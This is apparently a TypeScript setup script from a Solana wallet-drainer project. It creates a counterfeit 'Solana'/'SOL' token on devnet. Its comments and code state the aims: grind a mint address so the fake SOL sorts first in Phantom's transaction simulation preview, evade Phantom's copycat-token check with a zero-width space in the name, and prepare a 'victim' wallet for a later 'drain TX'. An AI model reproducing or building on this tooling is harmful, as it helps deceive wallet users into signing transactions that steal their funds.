/**
 * Regenerate Fake SOL Mint with Low Base58 Address
 * 
 * Phantom wallet sorts balance changes by mint address (base58 ascending).
 * Our current fake SOL mint (96jqi...) sorts AFTER fake USDC mint (84RVE...),
 * causing USDC to display before SOL in the simulation preview.
 * 
 * This script grinds for a new keypair with a base58 address that sorts
 * BEFORE the USDC mint, then creates the new fake SOL mint on devnet.
 * 
 * Run with: npx tsx scripts/regen-fake-sol-mint.ts
 */

import {
  Connection,
  Keypair,
  PublicKey,
  SystemProgram,
  Transaction,
  TransactionInstruction,
  sendAndConfirmTransaction,
  SYSVAR_RENT_PUBKEY,
} from '@solana/web3.js';
import {
  TOKEN_PROGRAM_ID,
  MINT_SIZE,
  createInitializeMintInstruction,
  createSetAuthorityInstruction,
  AuthorityType,
  getAssociatedTokenAddressSync,
  createAssociatedTokenAccountInstruction,
} from '@solana/spl-token';
import * as fs from 'fs';
import * as path from 'path';

// ============================================================================
// CONFIG
// ============================================================================

const DEVNET_RPC = 'https://api.devnet.solana.com';
const PROGRAM_ID = new PublicKey('UtUDyXtANtauwEwANb38WLDaoVdHyZUKMWub6iq6tgR');
const METADATA_PROGRAM_ID = new PublicKey('metaqbxxUerdq28cj1RbAWkYQm3ybzjb6a8bt518x1s');

// The USDC fake mint we need to sort BEFORE
const USDC_FAKE_MINT = '84RVEujhUeEbYeAumdsVWt2bzmRisxNjpLaUSNGF6okR';

// Victim wallet for pre-minting ATA
const VICTIM_WALLET = '6YdgzBTZwskaWfyfsuWEf1orvV3KGYp2PZKAtShwnRxU';

// Zero-width space for Phantom copycat bypass
const ZW = '\u200B';
const FAKE_SOL_TOKEN = { name: `S${ZW}olana`, symbol: `S${ZW}OL`, decimals: 9 };

// ============================================================================
// METADATA INSTRUCTION BUILDER
// ============================================================================

function getMetadataPDA(mint: PublicKey): PublicKey {
  const [pda] = PublicKey.findProgramAddressSync(
    [
      Buffer.from('metadata'),
      METADATA_PROGRAM_ID.toBuffer(),
      mint.toBuffer(),
    ],
    METADATA_PROGRAM_ID
  );
  return pda;
}

function buildCreateMetadataV3Instruction(
  metadataPDA: PublicKey,
  mint: PublicKey,
  mintAuthority: PublicKey,
  payer: PublicKey,
  updateAuthority: PublicKey,
  name: string,
  symbol: string,
  uri: string = ''
): TransactionInstruction {
  const nameBuffer = Buffer.from(name);
  const symbolBuffer = Buffer.from(symbol);
  const uriBuffer = Buffer.from(uri);

  const dataSize =
    1 + 4 + nameBuffer.length + 4 + symbolBuffer.length +
    4 + uriBuffer.length + 2 + 1 + 1 + 1 + 1 + 1;

  const data = Buffer.alloc(dataSize);
  let offset = 0;

  data.writeUInt8(33, offset); offset++;
  data.writeUInt32LE(nameBuffer.length, offset); offset += 4;
  nameBuffer.copy(data, offset); offset += nameBuffer.length;
  data.writeUInt32LE(symbolBuffer.length, offset); offset += 4;
  symbolBuffer.copy(data, offset); offset += symbolBuffer.length;
  data.writeUInt32LE(uriBuffer.length, offset); offset += 4;
  uriBuffer.copy(data, offset); offset += uriBuffer.length;
  data.writeUInt16LE(0, offset); offset += 2;
  data.writeUInt8(0, offset); offset++; // creators: None
  data.writeUInt8(0, offset); offset++; // collection: None
  data.writeUInt8(0, offset); offset++; // uses: None
  data.writeUInt8(1, offset); offset++; // is_mutable: true
  data.writeUInt8(0, offset); offset++; // collection_details: None

  return new TransactionInstruction({
    programId: METADATA_PROGRAM_ID,
    keys: [
      { pubkey: metadataPDA, isSigner: false, isWritable: true },
      { pubkey: mint, isSigner: false, isWritable: false },
      { pubkey: mintAuthority, isSigner: true, isWritable: false },
      { pubkey: payer, isSigner: true, isWritable: true },
      { pubkey: updateAuthority, isSigner: false, isWritable: false },
      { pubkey: SystemProgram.programId, isSigner: false, isWritable: false },
      { pubkey: SYSVAR_RENT_PUBKEY, isSigner: false, isWritable: false },
    ],
    data: data.subarray(0, offset),
  });
}

// ============================================================================
// KEYPAIR GRINDING
// ============================================================================

function grindLowAddressKeypair(targetPrefix: string, maxAttempts: number = 1_000_000): Keypair {
  console.log(`\n🔍 Grinding for keypair with base58 address < "${targetPrefix}"...`);
  
  let best = Keypair.generate();
  let bestAddr = best.publicKey.toBase58();
  let attempts = 0;
  
  for (let i = 0; i < maxAttempts; i++) {
    const kp = Keypair.generate();
    const addr = kp.publicKey.toBase58();
    attempts++;
    
    // We want address that sorts BEFORE the target in base58
    if (addr < targetPrefix) {
      console.log(`  ✅ Found after ${attempts} attempts: ${addr}`);
      console.log(`  ✅ Sorts before USDC mint: "${addr.slice(0, 10)}" < "${targetPrefix.slice(0, 10)}"`);
      return kp;
    }
    
    // Track the best (lowest) we've found so far
    if (addr < bestAddr) {
      bestAddr = addr;
      best = kp;
    }
    
    if (i > 0 && i % 100_000 === 0) {
      console.log(`  ... ${i} attempts, best so far: ${bestAddr.slice(0, 15)}...`);
    }
  }
  
  // If we didn't find one that's strictly lower, return the best
  console.log(`  ⚠️ Best found after ${attempts} attempts: ${bestAddr}`);
  if (bestAddr < targetPrefix) {
    console.log(`  ✅ It sorts before USDC mint!`);
    return best;
  }
  
  throw new Error(`Could not find keypair sorting before ${targetPrefix} in ${maxAttempts} attempts`);
}

// ============================================================================
// MAIN
// ============================================================================

async function main() {
  console.log('🔄 Fake SOL Mint Regeneration (Low Address)\n');
  console.log(`Target: find mint address that sorts BEFORE ${USDC_FAKE_MINT.slice(0, 15)}...`);

  const connection = new Connection(DEVNET_RPC, 'confirmed');

  // Load authority keypair
  const keypairPath = path.join(__dirname, '../keypair.json');
  if (!fs.existsSync(keypairPath)) {
    console.error('❌ Authority keypair not found at', keypairPath);
    process.exit(1);
  }

  const keypairData = JSON.parse(fs.readFileSync(keypairPath, 'utf8'));
  const authority = Keypair.fromSecretKey(new Uint8Array(keypairData));
  console.log(`Authority: ${authority.publicKey.toBase58()}`);

  // Check balance
  const balance = await connection.getBalance(authority.publicKey);
  console.log(`Balance: ${(balance / 1e9).toFixed(4)} SOL`);
  if (balance < 0.05 * 1e9) {
    console.error('❌ Insufficient balance. Need at least 0.05 SOL');
    process.exit(1);
  }

  // Compute program authority PDA
  const [programAuthority] = PublicKey.findProgramAddressSync(
    [Buffer.from('authority')],
    PROGRAM_ID
  );
  console.log(`Program PDA: ${programAuthority.toBase58()}`);

  // ========================================================================
  // STEP 1: Grind for a low-address keypair
  // ========================================================================
  
  // We want an address starting with '1'-'7' (before '8' in base58).
  // About 7/58 ≈ 12% of random keys qualify, so ~8 attempts on average.
  // But to be safe, we target sorting before the full USDC address.
  const newSolKeypair = grindLowAddressKeypair(USDC_FAKE_MINT);
  
  console.log(`\n📝 New Fake SOL Mint: ${newSolKeypair.publicKey.toBase58()}`);
  
  // Verify sorting
  const newAddr = newSolKeypair.publicKey.toBase58();
  console.log(`\n📊 Sort verification:`);
  console.log(`   New SOL: ${newAddr}`);
  console.log(`   USDC:    ${USDC_FAKE_MINT}`);
  console.log(`   SOL < USDC? ${newAddr < USDC_FAKE_MINT ? '✅ YES' : '❌ NO'}`);

  // ========================================================================
  // STEP 2: Create the mint on devnet
  // ========================================================================
  
  console.log(`\n🪙 Creating new fake SOL mint on devnet...`);
  
  const mintRent = await connection.getMinimumBalanceForRentExemption(MINT_SIZE);
  const metadataPDA = getMetadataPDA(newSolKeypair.publicKey);

  const createMintTx = new Transaction().add(
    // 1. Create mint account
    SystemProgram.createAccount({
      fromPubkey: authority.publicKey,
      newAccountPubkey: newSolKeypair.publicKey,
      space: MINT_SIZE,
      lamports: mintRent,
      programId: TOKEN_PROGRAM_ID,
    }),
    // 2. Initialize mint
    createInitializeMintInstruction(
      newSolKeypair.publicKey,
      FAKE_SOL_TOKEN.decimals,
      authority.publicKey,    // temp mint authority
      null,                   // no freeze authority
      TOKEN_PROGRAM_ID
    ),
    // 3. Create metadata
    buildCreateMetadataV3Instruction(
      metadataPDA,
      newSolKeypair.publicKey,
      authority.publicKey,
      authority.publicKey,
      authority.publicKey,
      FAKE_SOL_TOKEN.name,
      FAKE_SOL_TOKEN.symbol,
      ''
    ),
    // 4. Transfer mint authority to PDA
    createSetAuthorityInstruction(
      newSolKeypair.publicKey,
      authority.publicKey,
      AuthorityType.MintTokens,
      programAuthority,
      [],
      TOKEN_PROGRAM_ID
    )
  );

  const sig = await sendAndConfirmTransaction(connection, createMintTx, [authority, newSolKeypair], {
    commitment: 'confirmed',
  });
  console.log(`  ✅ Mint created: ${newSolKeypair.publicKey.toBase58()}`);
  console.log(`     TX: ${sig}`);

  // ========================================================================
  // STEP 3: Pre-mint to victim (create ATA + mint via authority before PDA transfer)
  // ========================================================================
  // NOTE: We already transferred authority to PDA, so we can't mint directly.
  // The actual minting happens via the on-chain program's IX_FAKE_MINT.
  // But we DO need the victim's ATA to exist. It'll be created in the drain TX.

  // ========================================================================
  // STEP 4: Update fake-tokens.json
  // ========================================================================
  
  const configPath = path.join(__dirname, '../config/fake-tokens.json');
  const config = JSON.parse(fs.readFileSync(configPath, 'utf-8'));
  
  const oldSolMint = config.fakeSolMint;
  console.log(`\n📝 Updating fake-tokens.json...`);
  console.log(`   Old SOL mint: ${oldSolMint}`);
  console.log(`   New SOL mint: ${newSolKeypair.publicKey.toBase58()}`);
  
  // Update fakeSolMint
  config.fakeSolMint = newSolKeypair.publicKey.toBase58();
  
  // Update allFakeMints: remove old, add new
  config.allFakeMints = config.allFakeMints.filter((m: string) => m !== oldSolMint);
  config.allFakeMints.push(newSolKeypair.publicKey.toBase58());
  
  // Update timestamp
  config.updatedAt = new Date().toISOString();
  
  fs.writeFileSync(configPath, JSON.stringify(config, null, 2));
  console.log(`  ✅ Config updated`);

  // ========================================================================
  // SUMMARY
  // ========================================================================

  console.log('\n' + '='.repeat(60));
  console.log('FAKE SOL MINT REGENERATION COMPLETE');
  console.log('='.repeat(60));
  console.log(`Old SOL mint:  ${oldSolMint} (started with '${oldSolMint[0]}')`);
  console.log(`New SOL mint:  ${newSolKeypair.publicKey.toBase58()} (starts with '${newAddr[0]}')`);
  console.log(`USDC mint:     ${USDC_FAKE_MINT} (starts with '8')`);
  console.log(`Sort order:    SOL "${newAddr.slice(0, 6)}" < USDC "84RVEu" → SOL shows FIRST ✅`);
  console.log('='.repeat(60));
  console.log('\n⚠️  Restart the backend server to pick up the new config.');
  console.log('⚠️  The victim\'s fake SOL ATA will be created in the next drain TX.');
}

main().catch(console.error);
